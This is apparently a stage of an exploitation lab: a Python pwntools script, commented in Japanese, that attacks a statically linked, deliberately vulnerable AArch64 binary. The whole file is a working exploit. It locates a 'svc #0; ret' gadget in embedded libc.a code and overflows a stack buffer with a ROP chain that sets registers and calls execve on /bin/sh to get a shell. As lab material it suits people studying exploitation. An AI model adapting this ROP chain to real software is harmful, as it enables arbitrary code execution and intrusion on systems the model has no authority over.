"""静的リンクで libc 無し。syscall を直に組む（Lv20）。"""

from .common import *

from . import marker as stage_marker

__NR_EXECVE = 221


def main() -> bool:
    """静的リンク版: libc が無いので syscall を直接組む。

    動的リンクの段階は「libc を漏らして system を呼ぶ」方向に伸びたが、静的リンクでは
    libc.so が無いので ret2libc も GOT 書き換えも %s のリークも使えない。代わりに
    libc.a のコードがバイナリ内にあるので、svc #0（syscall）のガジェットは 130 個ある。
    ここでは __getpid の中にある svc #0 ; ret を借りて execve を直に叩く。

    No PIE なのでリークも要らない。main / vuln のフレームには canary を置いていない
    （checksec は libc.a 由来の `__stack_chk_fail` を拾って canary=yes と表示するが、
    この溢れには効かない）。
    """
    elf = ELF(binary("hello_aarch64_static"), checksec=False)
    g = lambda n: elf.symbols[n]
    # svc #0 ; ret をバイナリ内から探す（静的真なら libc.a のコードがそのまま入る）。
    # 自前の gadget_syscall も当たるので、libc.a 側（__getpid の近く）を選ぶ。
    with context.local(arch="aarch64", os="linux"):
        hits = list(elf.search(asm("svc #0; ret")))
    anchor = elf.symbols.get("__getpid", 0)
    svc = min(hits, key=lambda a: abs(a - anchor)) if hits else None
    if svc is None:
        log.failure("libc.a 内に `svc #0; ret` ガジェットが見つからない")
        return False

    chain = (p64(g("gadget_set_x0")) + p64(g("binsh"))
             + p64(g("gadget_set_x1")) + p64(g("argv_static"))
             + p64(g("gadget_set_x2")) + p64(0)
             + p64(g("gadget_set_x8")) + p64(__NR_EXECVE)
             + p64(svc))
    payload = b"A" * OFFSET + b"B" * 8 + chain        # buf[256] + 保存 x29 + 保存 x30

    io = process(binary("hello_aarch64_static"))
    try:
        io.send(payload)
        io.shutdown("send")
        out = io.recvall(timeout=6).decode(errors="replace")
    finally:
        io.close()
    log.success(f"execve via libc.a の svc={svc:#x}（PIE 無し・libc.so 無し）")
    print(out[-OUT_TAIL:])
    return stage_marker(20) in out


def run() -> bool:
    return main()
